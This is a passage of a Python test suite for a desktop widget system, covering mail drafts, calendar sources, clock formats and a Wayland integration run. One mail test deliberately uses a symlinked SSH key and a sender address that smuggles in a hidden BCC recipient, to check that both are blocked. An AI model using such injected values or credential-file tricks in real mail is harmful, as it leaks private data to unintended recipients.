        self.assertEqual(card.last_good_data, {'subject': 'Re: Cabin', 'sender': 'Zoë', 'snippet': 'I can drive.'})

        # The reply still goes to the person whose message was pinned.
        result = broker.perform_widget_action(wid, 'mail.compose_draft', dropped_text='See you & bye')
        self.assertTrue(result['draft']['unsent'])
        opened.assert_called_once_with('Mail', args=['mailto:alex@example.org?subject=Re%3A%20Cabin'
                                                     '&body=See%20you%20%26%20bye'])

        # Dropped files become copies in Mail's own unsent draft store.
        opened.reset_mock()
        note = root / 'Map.txt'
        note.write_text('North', encoding='utf-8')
        for action in ('mail.compose_draft', 'files.drop_copy'):
            result = broker.perform_widget_action(wid, action, dropped_paths=[str(note)])
            self.assertEqual(result['draft']['attachments'], ['Map.txt'])
        url = opened.call_args.kwargs['args'][0]
        drafts = root / '.local/state/lumenstep/mail/drafts'
        self.assertEqual(len(list(drafts.iterdir())), 2)
        path = drafts / f"draft-{url.removeprefix('lumen-draft:')}.json"
        self.assertEqual(path.stat().st_mode & 0o777, 0o600)
        draft = json.loads(path.read_text(encoding='utf-8'))
        self.assertEqual(draft['files'], [{'name': 'Map.txt', 'data': 'Tm9ydGg=', 'size': 5}])
        self.assertEqual((draft['to'], draft['delivery']), ('alex@example.org', ''))

        # Credentials, links and folders never reach a draft.
        opened.reset_mock()
        (root / '.ssh').mkdir()
        key = root / '.ssh/id_test'
        key.write_text('private', encoding='utf-8')
        link = root / 'Harmless.txt'
        link.symlink_to(key)
        for denied in (key, link, root / 'Mailboxes', root / 'missing'):
            with self.subTest(denied=denied.name):
                self.assertFalse(broker.perform_widget_action(
                    wid, 'mail.compose_draft', dropped_paths=[str(note), str(denied)])['ok'])
        self.assertEqual(len(list(drafts.iterdir())), 2)
        opened.assert_not_called()

        _, shielded = self._pin(broker, **{**pin, 'mailbox_path': str(key), 'sender_email': 'x@example.org?bcc=y@z.org'})
        self.assertEqual(shielded.settings['mailbox_path'], '')
        self.assertEqual(shielded.settings['sender_email'], '')
        self.assertEqual(shielded.last_good_data['snippet'], 'Pinned text')

        # An exported card carries none of the pinned message.
        archive = root / 'thread.lumenwidget'
        self.assertTrue(broker.export_widget_bundle(wid, archive)['ok'])
        for private in ('alex@example.org', 'one@example.org', 'Cabin', str(root)):
            self.assertNotIn(private, archive.read_text(encoding='utf-8'))
        self.assertTrue(broker.import_widget_preview(archive, raise_studio=False)['ok'])

    def test_43_button_labels_fit_the_width_the_host_paints(self) -> None:
        bundles = [item['bundle'] for item in widgets.builtin_catalog()]
        bundles += [widget_producers.build_bundle(kind) for kind in ('feed', 'recording', 'mail_thread')]
        for bundle in bundles:
            settings = {key: field.get('default') for key, field in (bundle.get('settings') or {}).items()}
            for size in bundle['sizes']:
                solved = widgets.solve_widget_layout(bundle, size, bundle['sample'], settings=settings)
                for button in _buttons(solved['tree']):
                    with self.subTest(widget=bundle['name'], size=size, label=button['fullLabel']):
                        self.assertEqual(button['label'], button['fullLabel'])
                        self.assertGreaterEqual(button['frame']['w'] - 4,
                                                widgets._button_label_width(button['label']))
        # Wide letters count as wide, so a short unit is not cut off beside its reading.
        chart = {'widget': 1, 'name': 'Climb', 'sizes': ['wide'], 'view': {'type': 'column', 'children': [
            {'type': 'sparkline', 'values': [1, 2], 'label': 'Climb', 'current': '1,240', 'unit': 'm'}]}}
        spark = widgets.solve_widget_layout(chart, 'wide', {})['tree']['children'][0]
        self.assertEqual(spark['current'], spark['fullCurrent'])
        self.assertGreaterEqual(spark['currentBox']['w'], 50)
        # A decorative symbol gives way before the words do.
        row = {'widget': 1, 'name': 'Row', 'sizes': ['small'], 'view': {'type': 'row', 'children': [
            {'type': 'button', 'label': 'Resume', 'icon': 'play', 'action': 'bookmark.restore'},
            {'type': 'button', 'label': 'Capture', 'action': 'bookmark.capture'}]}}
        self.assertEqual([(b['label'], b['icon']) for b in _buttons(widgets.solve_widget_layout(row, 'small', {})['tree'])],
                         [('Resume', None), ('Capture', None)])

    def _online_calendar(self, broker, rows, answering=lambda source: True):
        """Serve `library.sock` as Online Accounts does: one JSON line in, one out."""
        broker.runtime_dir.mkdir(parents=True, exist_ok=True)
        server = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
        self.addCleanup(server.close)
        server.bind(str(broker.runtime_dir / 'library.sock'))
        server.listen(8)

        def serve():
            while True:
                try:
                    client, _ = server.accept()
                except OSError:
                    return
                with client, client.makefile('rw', encoding='utf-8') as stream:
                    request = json.loads(stream.readline())
                    if request['op'] == 'sources':
                        reply = {'sources': [{'source': key, 'name': key} for key in rows]}
                    elif answering(request['source']):
                        reply = {'rows': rows[request['source']]}
                    else:
                        reply = {'error': 'Busy'}
                    stream.write(json.dumps(reply) + '\n')
                    stream.flush()

        threading.Thread(target=serve, daemon=True).start()

    @staticmethod
    def _online_event(title, start, *, days=0, location=''):
        if days:
            first, last = start.date(), start.date() + timedelta(days=days)
            values = [title, first.isoformat(), last.isoformat(), location]
            start = datetime.combine(first, datetime.min.time())
            end = start + timedelta(days=days)
        else:
            end = start + timedelta(minutes=30)
            values = [title, start.isoformat(), end.isoformat(), location]
        return {'title': title, 'start': start.timestamp(), 'end': end.timestamp(), 'allDay': bool(days), 'values': values}

    def test_44_up_next_reads_online_accounts_and_counts_to_appointments(self) -> None:
        broker, root = self._widget_broker()
        today = datetime.now().replace(hour=0, minute=0, second=0, microsecond=0)
        tomorrow = today + timedelta(days=1)
        rows = {
            'work': [self._online_event('Christmas Eve', tomorrow, days=1)],
            'home': [self._online_event('Vet Appointment', tomorrow.replace(hour=8), location='Clinic')],
        }
        answers = {'work': True, 'home': True}
        self._online_calendar(broker, rows, answers.get)
        wid = self._install_template(broker, 'up-next-calendar', size='wide')
        card = broker._placed[wid]
        data = card.last_good_data
        self.assertEqual(data['title'], 'Vet Appointment')
        self.assertEqual(datetime.fromisoformat(data['start_iso']).replace(tzinfo=None), tomorrow.replace(hour=8))
        self.assertEqual(data['when_label'], 'Tomorrow · 08:00 · Clinic')
        self.assertEqual(data['upcoming'], [{'title': 'Vet Appointment', 'detail': '08:00'},
                                            {'title': 'Christmas Eve', 'detail': 'All day'}])

        # Local events join them, and an all-day event on an earlier day still comes first.
        store = root / 'GNUstep/Library/LumenCalendar/Stores'
        store.mkdir(parents=True)
        (store / 'Local.ics').write_text(
            'BEGIN:VCALENDAR\nBEGIN:VEVENT\nUID:1\nSUMMARY:Studio Week\n'
            f'DTSTART;VALUE=DATE:{today - timedelta(days=2):%Y%m%d}\nDTEND;VALUE=DATE:{today + timedelta(days=1):%Y%m%d}\n'
            'END:VEVENT\nEND:VCALENDAR\n', encoding='utf-8')
        broker._on_source_data_event(wid)
        data = card.last_good_data
        self.assertEqual((data['title'], data['when_label'], data['start_iso']), ('Studio Week', 'Today · All day', ''))
        self.assertEqual(len(data['upcoming']), 3)
        tree = json.dumps(broker.snapshot_for_ui()['widgets'][0]['tree'], ensure_ascii=False)
        self.assertIn('"text": "Today", "label": "All day"', tree)
        self.assertNotIn('Done', tree)
        (store / 'Local.ics').unlink()

        # A calendar that does not answer keeps its events; one that answers with none loses them.
        answers['home'] = False
        rows['work'].clear()
        broker._on_source_data_event(wid)
        self.assertEqual([row['title'] for row in card.last_good_data['upcoming']], ['Vet Appointment'])
        answers['home'] = True
        rows['home'].clear()
        broker._on_source_data_event(wid)
        self.assertIsNone(card.last_good_data)

    def test_48_clock_sizes_fit_every_card_in_both_formats(self) -> None:
        def readings(tree):
            found = [tree] if tree['type'] in ('number', 'text', 'countdown') else []
            return found + [r for child in tree.get('children', []) for r in readings(child)]

        catalog = {item['template_id']: item['bundle'] for item in widgets.builtin_catalog()}
        for mode, noon in (('12h', '12:45 PM'), ('24h', '12:45')):
            clock_format.write_clock_format_pref(mode, personal=False)
            sheet = self.shots_dir / f'someones-sky-{mode}.png' if self.shots_dir else None
            sky = {**catalog['someones-sky'], 'sample': {**catalog['someones-sky']['sample'], 'clock': '12:45'}}
            bundles = [sky, *(item['bundle'] for item in widgets.builtin_catalog())]
            for bundle in bundles:
                checked = widgets.validate_widget_bundle(bundle, contact_sheet_path=sheet if bundle is sky else None)
                self.assertTrue(checked['valid'], (mode, bundle['name'], checked['errors']))
                self.assertEqual([(c['passed'], c['clip_px'], c['overlap_px']) for c in checked['cells'] if c['enforced']],
                                 [(True, 0.0, 0.0)] * 4 * len(bundle['sizes']), (mode, bundle['name']))
            for size in ('small', 'wide'):
                for wall in ('12:45', '22:48', '00:08'):  # nothing is shortened, even with the widest digits
                    clock = readings(widgets.solve_widget_layout(sky, size, {**sky['sample'], 'clock': wall})['tree'])[1]
                    self.assertEqual(clock['fontSize'], 40)
                    self.assertEqual(' '.join(filter(None, (clock['text'], clock['meridiem']))), clock['fullText'])
                self.assertEqual(readings(widgets.solve_widget_layout(sky, size, sky['sample'])['tree'])[1]['fullText'], noon)
            small = readings(widgets.solve_widget_layout(sky, 'small', sky['sample'])['tree'])[1]
            self.assertEqual((small['text'], small['meridiem']), ('12:45', 'PM' if mode == '12h' else ''))
            # A card saved before `"format": "time"` keeps its digits too.
            old = json.loads(json.dumps(sky))
            for key in ('format', 'timeFormat'):
                del old['view']['children'][1][key]
            card = widgets.solve_widget_layout(old, 'small', {**sky['sample'], 'clock': noon})
            self.assertEqual(readings(card['tree'])[1]['text'], '12:45')

        # One card may keep its own format.
        day = datetime(2026, 12, 23, 6, 30, tzinfo=timezone.utc)
        self.assertEqual(widgets.compute_solar_sky('Tokyo', day)['clock'], '15:30')
        self.assertEqual(widgets.compute_solar_sky('Tokyo', day, time_format='12h')['clock'], '3:30 PM')
        fixed = widgets.solve_widget_layout(sky, 'wide', sky['sample'], settings={'time_format': '12h'})
        self.assertEqual(readings(fixed['tree'])[1]['text'], '12:45 PM')

    def test_49_time_format_nodes(self) -> None:
        def solve(node, **data):
            bundle = {'widget': 1, 'name': 'Time', 'sizes': ['wide'], 'sample': data, 'empty': 'None',
                      'view': {'type': 'column', 'children': [node]}}
            return widgets.validate_widget_bundle(bundle), widgets.solve_widget_layout(bundle, 'wide', data)[
                'tree']['children'][0].get('fullText')

        for node, key in (({'type': 'text'}, 'text'), ({'type': 'number'}, 'value')):
            node = {**node, key: '$at', 'format': 'time'}
            for mode, shown in (('12h', '5:15 PM'), ('24h', '17:15')):
                clock_format.write_clock_format_pref(mode, personal=False)
                for value in ('2026-12-23T17:15:00', '17:15', '5:15 PM'):
                    checked, text = solve(node, at=value)
                    self.assertTrue(checked['valid'], checked['errors'])
                    self.assertEqual(text, shown)
                self.assertEqual(solve({**node, 'timeFormat': '24h'}, at='17:15')[1], '17:15')
                self.assertEqual(solve({**node, 'timeFormat': '12h'}, at='17:15')[1], '5:15 PM')
                self.assertEqual(solve(node, at='At dawn')[1], 'At dawn')
            for bad in ({'timeFormat': '25h'}, {'timeFormat': ['12h']}):
                self.assertFalse(solve({**node, **bad}, at='17:15')[0]['valid'], bad)
            # Widgets saved with a format that was always ignored must keep loading.
            self.assertTrue(solve({**node, 'format': 'plain'}, at='17:15')[0]['valid'])
        self.assertEqual(solve({'type': 'text', 'text': '$at'}, at='17:15')[1], '17:15')

    def test_50_scripts_format_times_as_the_user_prefers(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            script = Path(td) / 'source.py'
            script.write_text(
                "from datetime import datetime\n"
                "def load(ctx):\n"
                "    when = datetime(2026, 12, 23, 17, 15)\n"
                "    values = (when, when.timestamp(), when.isoformat(), '17:15')\n"
                "    try:\n"
                "        ctx.format_time('soon')\n"
                "    except ValueError:\n"
                "        return {'mode': ctx.time_format, 'day': ctx.use_24h, 'shown': [ctx.format_time(v) for v in values]}\n",
                encoding='utf-8')
            for mode, shown in (('12h', '5:15 PM'), ('24h', '17:15')):
                data = widgets.run_python_provider(script, {'time_format': mode})['data']
                self.assertEqual(data, {'mode': mode, 'day': mode == '24h', 'shown': [shown] * 4})

    def test_51_changing_the_clock_format_updates_placed_widgets(self) -> None:
        broker, root = self._widget_broker()
        tomorrow = datetime.now().replace(hour=17, minute=15, second=0, microsecond=0) + timedelta(days=1)
        event = {'title': 'Studio Review', 'start': tomorrow, 'allDay': False, 'location': ''}
        self.enterContext(patch.object(broker, '_read_online_calendar', return_value=[event]))
        next_up = self._install_template(broker, 'up-next-calendar', size='large')
        sky = self._install_template(broker, 'someones-sky')
        fixed = self._install_template(broker, 'someones-sky')
        broker._placed[fixed].settings = {'time_format': '24h'}
        mark = self._install_template(broker, 'work-bookmark')
        broker._placed[mark].state = {'snapshot': {'windows': [], 'saved_iso': tomorrow.isoformat()}}
        habit = self._install_template(broker, 'daily-question')
        bundle, source, _ = widgets.synthesize_widget_locally('custom python widget')
        script = broker.install_widget(bundle, source_py=source)['widget_id']
        habit_wakeups = broker._placed[habit].wakeup_count

        for mode, event_time, pattern in (('12h', '5:15 PM', r'\d{1,2}:\d\d [AP]M'), ('24h', '17:15', r'\d\d:\d\d')):
            clock_format.write_clock_format_pref(mode, personal=False)
            with patch.object(broker, '_broadcast') as broadcast:
                broker.on_clock_format_changed()
            broadcast.assert_called_once()
            data = {wid: w.last_good_data for wid, w in broker._placed.items()}
            self.assertEqual(data[next_up]['when_label'], f'Tomorrow · {event_time}')
            self.assertEqual(data[next_up]['upcoming'][0]['detail'], event_time)
            self.assertRegex(data[sky]['clock'], rf'^{pattern}$')
            self.assertRegex(data[fixed]['clock'], r'^\d\d:\d\d$')
            self.assertEqual(data[mark]['saved_at'], f'Saved {event_time}')
            self.assertRegex(data[script]['updated'], rf'^Updated {pattern}$')
            self.assertIn(event_time, json.dumps(broadcast.call_args.args[0]['widgets'], ensure_ascii=False))
            ten = clock_format.format_value('10:00', mode=mode)
            self.assertEqual(broker._draft_bundle['sample']['when_label'], f'Tomorrow · {ten}')
        self.assertEqual(broker._placed[habit].wakeup_count, habit_wakeups)

        # A covered card stays asleep.
        broker._placed[sky].occluded = True
        wakeups = broker._placed[sky].wakeup_count
        broker.on_clock_format_changed()
        self.assertEqual(broker._placed[sky].wakeup_count, wakeups)

    def test_45_shell_reads_online_calendars_off_its_main_thread(self) -> None:
        broker, _root = self._widget_broker()
        wid = self._install_template(broker, 'up-next-calendar')
        broker.desktop = SimpleNamespace(settings=None)
        start = datetime.now() + timedelta(days=1)
        release, threads, idle = threading.Event(), [], []

        def fetch(*_args, **_kwargs):
            threads.append(threading.current_thread())
            release.wait(5)
            return [{'title': 'Planning', 'start': start, 'allDay': False, 'source': 'work'}]

        with (patch.object(widgets.clock_calendar, 'fetch_online_events_in_range', fetch),
              patch.object(widgets.GLib, 'idle_add', lambda call, *args: idle.append(call))):
            began = time.monotonic()
            for _ in range(3):
                broker._on_source_data_event(wid)
            self.assertLess(time.monotonic() - began, 1.0)
            release.set()
            _wait_until(lambda: idle, timeout=5, step=0.01)
        self.assertEqual(len(threads), 2, 'requests made during a read share one follow-up')
        self.assertNotIn(threading.main_thread(), threads)
        self.assertIsNone(broker._placed[wid].last_good_data)
        idle[0]()
        self.assertEqual(broker._placed[wid].last_good_data['title'], 'Planning')
        broker.desktop = None

    def test_46_online_calendar_revisions_are_watched(self) -> None:
        broker, _root = self._widget_broker()
        broker.runtime_dir.mkdir(parents=True, exist_ok=True)
        wid = self._install_template(broker, 'up-next-calendar')
        broker._bundle_dir(wid).mkdir(parents=True, exist_ok=True)
        broker._watch_bundle_dir(wid, broker._bundle_dir(wid))
        context = widgets.GLib.MainContext.default()
        for name in ('library.changed', 'accounts.updated'):
            with self.subTest(name=name), patch.object(broker, '_on_source_data_event') as event:
                self.assertIn(f'{name}:{wid}', broker._file_monitors)
                staged = broker.runtime_dir / '.staged'
                staged.write_text('new', encoding='utf-8')
                staged.replace(broker.runtime_dir / name)
                _wait_until(lambda: context.iteration(False) or event.called, timeout=5, step=0.01)
                _wait_until(lambda: not context.pending() and event.called, timeout=5, step=0.01)
                event.assert_called_with(wid)
        broker.remove_widget(wid)
        self.assertFalse([key for key in broker._file_monitors if key.endswith(wid)])

    def test_47_placed_live_widgets_never_show_sample_data(self) -> None:
        broker, root = self._widget_broker()
        folder = root / 'Empty'
        folder.mkdir()
        cases = (
            ('up-next-calendar', {}, 'No upcoming appointments'),
            ('folder-watch', {'folder': str(folder)}, 'Folder is empty'),
            ('live-job-watcher', {}, 'All background jobs complete'),
        )
        for template_id, settings, empty in cases:
            bundle = next(c['bundle'] for c in widgets.builtin_catalog() if c['template_id'] == template_id)
            for size in bundle['sizes']:
                with self.subTest(template=template_id, size=size):
                    result = broker.install_widget(bundle, size=size, settings=settings)
                    self.assertTrue(result['ok'], result)
                    self.assertGreater(broker._placed[result['widget_id']].last_updated_ts, 0)
                    placed = next(w for w in broker.snapshot_for_ui()['widgets'] if w['widget_id'] == result['widget_id'])
                    tree = json.dumps(placed['tree'], ensure_ascii=False)
                    self.assertIn(empty, tree)
                    for fake in ('Design Review', 'FieldNotes', 'Roadmap', 'Building packages'):
                        self.assertNotIn(fake, tree)

        # Live Jobs finishes only after a job has run, and new work reopens it.
        jobs = broker._placed[result['widget_id']]
        self.assertFalse(jobs.completed)
        for rows, completed in (([{'title': 'Render', 'completed': 1, 'total': 2}], False), ([], True),
                                ([{'title': 'Render', 'completed': 1, 'total': 2}], False)):
            broker.desktop = SimpleNamespace(settings=None, activities=SimpleNamespace(snapshot_rows=lambda rows=rows: rows))
            broker._refresh_widget(jobs, reason='action')
            self.assertEqual(jobs.completed, completed)
        broker.desktop = None

        # A source that fails outright has nothing to show either.
        bundle = next(c['bundle'] for c in widgets.builtin_catalog() if c['template_id'] == 'folder-watch')
        wid = broker.install_widget(bundle, settings={'folder': str(folder)})['widget_id']
        card = broker._placed[wid]
        card.last_updated_ts = 0.0
        with patch.object(broker, '_resolve_files_folder', side_effect=PermissionError('denied')):
            broker._refresh_widget(card, reason='retry')
        self.assertEqual(card.last_error, 'denied')
        placed = next(w for w in broker.snapshot_for_ui()['widgets'] if w['widget_id'] == wid)
        self.assertNotIn('Roadmap', json.dumps(placed['tree']))


def _buttons(node):
    if node.get('type') == 'button':
        yield node
    for child in node.get('children') or []:
        yield from _buttons(child)


def _wait_until(predicate, timeout: float = 12.0, step: float = 0.1):
    deadline = time.monotonic() + timeout
    last = None
    while time.monotonic() < deadline:
        last = predicate()
        if last:
            return last
        time.sleep(step)
    raise AssertionError(f'Timed out after {timeout}s waiting for condition (last={last!r})')


def _widget_rpc(sock_path: Path, op_payload: dict | None = None) -> dict:
    with socket.socket(socket.AF_UNIX, socket.SOCK_STREAM) as s:
        s.settimeout(5.0)
        s.connect(str(sock_path))
        buf = b''
        while b'\n' not in buf:
            chunk = s.recv(65536)
            if not chunk:
                break
            buf += chunk
        initial = json.loads(buf.split(b'\n', 1)[0].decode('utf-8'))
        if op_payload is None:
            return initial
        s.sendall((json.dumps(op_payload) + '\n').encode('utf-8'))
        buf2 = b''
        deadline = time.monotonic() + 5.0
        while time.monotonic() < deadline:
            try:
                s.settimeout(0.35)
                chunk = s.recv(65536)
                if not chunk:
                    break
                buf2 += chunk
                while b'\n' in buf2:
                    line, buf2 = buf2.split(b'\n', 1)
                    if line.strip():
                        initial = json.loads(line.decode('utf-8'))
                        if initial.get('op') == 'state':
                            return initial
            except socket.timeout:
                break
        return initial


def _pgrep_widgets() -> list[int]:
    proc = subprocess.run(['pgrep', '-f', 'LumenWidgets.app/LumenWidgets'], capture_output=True, text=True, check=False)
    return [int(x) for x in proc.stdout.split() if x.strip().isdigit()]


def _grim(path: Path) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    subprocess.run(['grim', str(path)], check=True)
    assert path.is_file() and path.stat().st_size > 2000, f'Empty screenshot: {path}'


def _find_atspi_widgets_app():
    import gi
    gi.require_version('Atspi', '2.0')
    from gi.repository import Atspi
    Atspi.init()
    desktop = Atspi.get_desktop(0)
    for i in range(desktop.get_child_count()):
        app = desktop.get_child_at_index(i)
        if app and 'LumenWidgets' in (app.get_name() or ''):
            return app
    return None


def _collect_atspi_buttons(node, out: list) -> None:
    if node is None:
        return
    try:
        role = node.get_role_name()
        name = node.get_name() or ''
        if any(kind in (role or '').lower() for kind in ('button', 'combo')) and name:
            out.append((name, node))
        for i in range(node.get_child_count()):
            _collect_atspi_buttons(node.get_child_at_index(i), out)
    except Exception:
        pass


def run_wayland_integration(shell_ui: str, shots_dir: Path) -> None:
    out_dir = Path(os.environ['LUMEN_OUT'])
    run_dir = Path(os.environ['LUMEN_RUN'])
    sock_path = run_dir / 'lumen-widgets.sock'

    # Start the full LumenStep shell (`desktop/shell.py`)
    shell_proc = subprocess.Popen(
        ['/usr/bin/python3', '-Bu', '/desktop/shell.py'],
        stdout=open(out_dir / 'shell.log', 'w', encoding='utf-8'),
        stderr=subprocess.STDOUT,
    )
    try:
        _wait_until(lambda: (out_dir / 'ready').exists() and sock_path.exists(), timeout=20.0)
        time.sleep(0.5)

        # 1. Purposeful Lifetime at boot: 0 placed widgets -> 0 LumenWidgets processes!
        assert _pgrep_widgets() == [], f'Expected 0 LumenWidgets processes when idle, got {_pgrep_widgets()}'

        # 2. Place 3 rich widgets on the desktop (`Someone's Sky`, `Daily Check-In`, `Up Next`)
        for idx, (tid, sz, px, py) in enumerate([
            ('someones-sky', 'small', 1248, 60),
            ('daily-question', 'wide', 1056, 252),
            ('up-next-calendar', 'wide', 1056, 444),
        ]):
            item = next(c for c in widgets.builtin_catalog() if c['template_id'] == tid)
            _widget_rpc(sock_path, {'op': 'place_template', 'template_id': tid, 'customize_first': False})
            snap = _widget_rpc(sock_path)
            wid = snap['widgets'][-1]['widget_id']
            _widget_rpc(sock_path, {'op': 'widget_resize', 'widget_id': wid, 'size': sz})
            _widget_rpc(sock_path, {'op': 'widget_move', 'widget_id': wid, 'x': px, 'y': py})

        _wait_until(lambda: len(_pgrep_widgets()) == 1, timeout=10.0)
        time.sleep(1.0)

        # Minimize startup Editor window first so the desktop widgets and Dusk wallpaper are in full view!
        subprocess.run(['wlrctl', 'toplevel', 'minimize', 'app_id:LumenEditor'], check=False)
        time.sleep(0.5)

        _grim(shots_dir / 'widgets-desktop-light.png')

        # 3. Verify Empty Wallpaper Right-Click Passthrough -> opens labwc `root-menu` with "Browse Widgets…"!
        subprocess.run(['wlrctl', 'pointer', 'move', '-10000', '-10000'], check=False)
        subprocess.run(['wlrctl', 'pointer', 'move', '120', '220'], check=True)
        subprocess.run(['wlrctl', 'pointer', 'click', 'right'], check=True)
        time.sleep(0.45)
        _grim(shots_dir / 'widgets-wallpaper-menu.png')
        # Click first item ("Browse Widgets…") in labwc root-menu (relative offset +55, +16 from cursor)!
        subprocess.run(['wlrctl', 'pointer', 'move', '55', '16'], check=True)
        subprocess.run(['wlrctl', 'pointer', 'click', 'left'], check=True)

        # Verify Browse Widgets Studio opens!
        _wait_until(
            lambda: subprocess.run(
                ['wlrctl', 'toplevel', 'find', 'app_id:LumenWidgets'],
                capture_output=True, check=False,
            ).returncode == 0,
            timeout=10.0,
        )
        time.sleep(0.7)
        _grim(shots_dir / 'widgets-studio-browse.png')

        # 4. Switch to "Create My Widget" Studio, generate a custom widget & capture!
        _widget_rpc(sock_path, {
            'op': 'draft_prompt',
            'prompt': 'Show me the next soccer game for Arsenal',
            'refine': False,
        })
        time.sleep(0.6)
        _grim(shots_dir / 'widgets-studio-create-light.png')

        # Switch to Dark mode, flip theplaced Daily Check-In widget to show Back-Face Provenance + LMForm!
        subprocess.run(['/usr/bin/lumen', 'theme', 'dark'], check=True)
        snap_now = _widget_rpc(sock_path)
        habit_id = snap_now['widgets'][1]['widget_id']
        _widget_rpc(sock_path, {'op': 'widget_flip', 'widget_id': habit_id})
        time.sleep(0.8)
        _grim(shots_dir / 'widgets-studio-create-dark.png')

        # Close Studio to capture clean Dark desktop with flipped provenance back face + front cards!
        _widget_rpc(sock_path, {'op': 'studio_close'})
        time.sleep(0.7)
        _grim(shots_dir / 'widgets-desktop-dark-flipped.png')
        _widget_rpc(sock_path, {'op': 'widget_flip', 'widget_id': habit_id})

        # 4b. Secondary click opens a card's menu over its buttons, and moves straight from one card's
        #     menu to another's. Remove works there without opening the studio.
        habit = _wait_until(lambda: next((w for w in _widget_rpc(sock_path)['widgets']
                                          if w['widget_id'] == habit_id and not w['flipped']), None), timeout=4.0)
        plus = next(_buttons(habit['tree']))['frame']
        up_next = _widget_rpc(sock_path)['widgets'][2]
        for x, y in ((up_next['x'] + 60, up_next['y'] + 120),
                     (habit['x'] + plus['x'] + plus['w'] / 2, habit['y'] + plus['y'] + plus['h'] / 2)):
            subprocess.run(['wlrctl', 'pointer', 'move', '-10000', '-10000'], check=True)
            subprocess.run(['wlrctl', 'pointer', 'move', str(int(x)), str(int(y))], check=True)
            subprocess.run(['wlrctl', 'pointer', 'click', 'right'], check=True)
            time.sleep(0.7)
        _grim(shots_dir / 'widgets-card-menu.png')
        # The headless seat has no keyboard until wtype attaches one, so let it settle first.
        subprocess.run(['wtype', '-s', '300', 'rem', '-s', '150', '-k', 'Return', '-s', '100'], check=True)
        left = _wait_until(lambda: (lambda ids: ids if habit_id not in ids else None)(
            [w['widget_id'] for w in _widget_rpc(sock_path)['widgets']]), timeout=5.0)
        assert len(left) == 2, f'Remove from the card menu took the wrong card: {left}'
        assert _widget_rpc(sock_path)['studio_open'] is False
        _widget_rpc(sock_path, {'op': 'undo_remove'})
        _wait_until(lambda: len(_widget_rpc(sock_path)['widgets']) == 3, timeout=4.0)

        # 5. Crash / SIGKILL Isolation: kill -9 LumenWidgets -> shell stays healthy!
        pids = _pgrep_widgets()
        assert len(pids) == 1
        os.kill(pids[0], signal.SIGKILL)
        time.sleep(0.4)
        assert shell_proc.poll() is None, 'LumenShell died when LumenWidgets received SIGKILL!'
        # Re-open Quick Peek or trigger publish so host respawns cleanly with saved widgets intact
        subprocess.run(['/usr/lib/lumenstep/show-notifications', 'widgets-peek'], check=True)
        _wait_until(lambda: len(_pgrep_widgets()) == 1, timeout=10.0)
        _widget_rpc(sock_path, {'op': 'peek_close'})
        time.sleep(0.5)

        # 6. Restore & maximize LumenEditor -> verify 10-Second 0.0 Wakeup Occlusion Freeze!
        have_editor = subprocess.run(
            ['wlrctl', 'toplevel', 'find', 'app_id:LumenEditor'],
            capture_output=True, check=False,
        ).returncode == 0
        editor_proc = None
        if not have_editor:
            editor_proc = subprocess.Popen(
                ['/opt/LumenEditor.app/LumenEditor', '-GSBackend', 'libgnustep-wayland', '-GSTheme', '/work/build/Lumen.theme'],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
            )
            _wait_until(
                lambda: subprocess.run(
                    ['wlrctl', 'toplevel', 'find', 'app_id:LumenEditor'],
                    capture_output=True, check=False,
                ).returncode == 0,
                timeout=12.0,
            )
        try:
            subprocess.run(['wlrctl', 'toplevel', 'unminimize', 'app_id:LumenEditor'], check=False)
            subprocess.run(['wlrctl', 'toplevel', 'focus', 'app_id:LumenEditor'], check=False)
            subprocess.run(['wlrctl', 'toplevel', 'maximize', 'app_id:LumenEditor'], check=True)
            _wait_until(
                lambda: all(w['occluded'] for w in _widget_rpc(sock_path)['widgets']),
                timeout=8.0,
            )

            before_snap = _widget_rpc(sock_path)
            before_wakeups = sum(w['wakeup_count'] for w in before_snap['widgets'])
            before_commits = before_snap['commit_serial']

            # Measure exact wakeups and commits over a full 10-second occluded window!
            time.sleep(10.2)

            after_snap = _widget_rpc(sock_path)
            after_wakeups = sum(w['wakeup_count'] for w in after_snap['widgets'])
            after_commits = after_snap['commit_serial']
            assert after_wakeups == before_wakeups, (
                f'Expected 0 wakeups while occluded over 10s, got {after_wakeups - before_wakeups}'
            )
            assert after_commits == before_commits, (
                f'Expected 0 surface commits while occluded over 10s, got {after_commits - before_commits}'
            )

            # 7. Super+W Quick Peek over maximized Editor + Live AT-SPI Screen-Reader Action Dispatch!
            subprocess.run(['/usr/bin/lumen', 'theme', 'light'], check=True)
            subprocess.run(['/usr/lib/lumenstep/show-notifications', 'widgets-peek'], check=True)
            _wait_until(lambda: _widget_rpc(sock_path)['quick_peek'] is True, timeout=6.0)
            time.sleep(0.8)
            _grim(shots_dir / 'widgets-quick-peek.png')

            app_node = _wait_until(_find_atspi_widgets_app, timeout=8.0)
            buttons: list = []
            _collect_atspi_buttons(app_node, buttons)
            btn_names = [n for n, _ in buttons]
            assert any('+1' in n for n in btn_names), f'Expected +1 button in AT-SPI tree, found {btn_names}'
            plus_btn = next(node for name, node in buttons if '+1' in name)
            act_iface = plus_btn.get_action_iface()
            assert act_iface is not None and act_iface.do_action(0)
            time.sleep(0.4)

            _widget_rpc(sock_path, {'op': 'peek_close'})
        finally:
            if editor_proc is not None:
                editor_proc.terminate()
            else:
                subprocess.run(['wlrctl', 'toplevel', 'minimize', 'app_id:LumenEditor'], check=False)

        # 7b. Structured Keep on Desktop pin_object, .lumenwidget Export/Import,
        #     desktop_enabled toggle, and System Settings -> Desktop & Dock verification!
        _widget_rpc(sock_path, {
            'op': 'pin_object',
            'kind': 'note',
            'title': 'Sprint Checklist',
            'text': '1. Ship Desktop Widgets\n2. Verify Debian packages',
        })
        _wait_until(lambda: len(_widget_rpc(sock_path)['widgets']) >= 4, timeout=6.0)
        first_wid = _widget_rpc(sock_path)['widgets'][0]['widget_id']
        exported_bundle = Path('/tmp/exported-up-next.lumenwidget')
        _widget_rpc(sock_path, {'op': 'widget_export', 'widget_id': first_wid, 'dest_path': str(exported_bundle)})
        _wait_until(lambda: exported_bundle.is_file(), timeout=4.0)
        subprocess.run(['/usr/lib/lumenstep/show-notifications', 'widgets', str(exported_bundle)], check=True)
        _wait_until(lambda: _widget_rpc(sock_path)['studio_open'] is True, timeout=6.0)
        _widget_rpc(sock_path, {'op': 'studio_close'})

        _widget_rpc(sock_path, {'op': 'set_desktop_enabled', 'enabled': False})
